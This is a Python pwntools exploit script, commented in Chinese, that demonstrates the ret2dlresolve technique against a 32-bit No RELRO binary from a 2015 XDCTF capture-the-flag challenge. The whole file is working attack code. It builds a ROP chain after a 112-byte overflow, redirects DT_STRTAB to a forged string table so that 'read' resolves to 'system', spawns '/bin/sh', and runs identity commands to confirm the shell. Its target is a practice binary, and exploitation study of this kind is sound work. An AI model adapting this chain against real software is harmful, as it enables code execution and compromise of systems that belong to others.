#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2dlresolve 演示：改写 .dynamic 的 DT_STRTAB，把 read 解析成 system。

靶子：advanced/main_no_relro_32（2015-XDCTF-pwn200，32 位，No RELRO）。
"""
from pwn import *
import os
import time

context(arch='i386', os='linux', log_level='error')

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BIN = os.path.join(ROOT, 'advanced', 'main_no_relro_32')

DT_STRTAB_PTR = 0x08049804 + 4   # .dynamic 中 DT_STRTAB 的 d_ptr
FAKE_DYNSTR = 0x080498e0         # .bss
BINSH = FAKE_DYNSTR + 0x100
READ_PLT_6 = 0x08048376          # read@plt 的第二条指令：push 8; jmp plt0
OFFSET = 112


def main():
    elf = ELF(BIN)
    rop = ROP(elf)

    rop.raw(b'a' * OFFSET)
    # 1) 把 DT_STRTAB 指针改成 .bss 里的假 dynstr
    rop.read(0, DT_STRTAB_PTR, 4)
    # 2) 写假 dynstr：把 "read" 替换成 "system"
    dynstr = elf.get_section_by_name('.dynstr').data().replace(b'read', b'system')
    rop.read(0, FAKE_DYNSTR, len(dynstr))
    # 3) 写 "/bin/sh"
    rop.read(0, BINSH, len(b'/bin/sh\x00'))
    # 4) 触发 read 的延迟解析：此时 DT_STRTAB 指向假表，解析出 system
    rop.raw(READ_PLT_6)
    rop.raw(0xdeadbeef)          # system 的假返回地址
    rop.raw(BINSH)               # system 的参数

    chain = rop.chain()
    assert len(chain) <= 256, len(chain)
    chain = chain.ljust(256, b'a')   # 第一次 read 固定读 256 字节

    p = process(BIN)
    p.recvuntil(b'Welcome to XDCTF2015~!\n')
    p.send(chain)
    p.send(p32(FAKE_DYNSTR))
    p.send(dynstr)
    p.send(b'/bin/sh\x00')
    time.sleep(0.5)
    p.sendline(b'echo; echo "uid=$(id -u)($(id -un))"; whoami; uname -m; echo __PWNED__')
    print(p.recvrepeat(2).decode(errors='replace'))
    p.close()


if __name__ == '__main__':
    main()
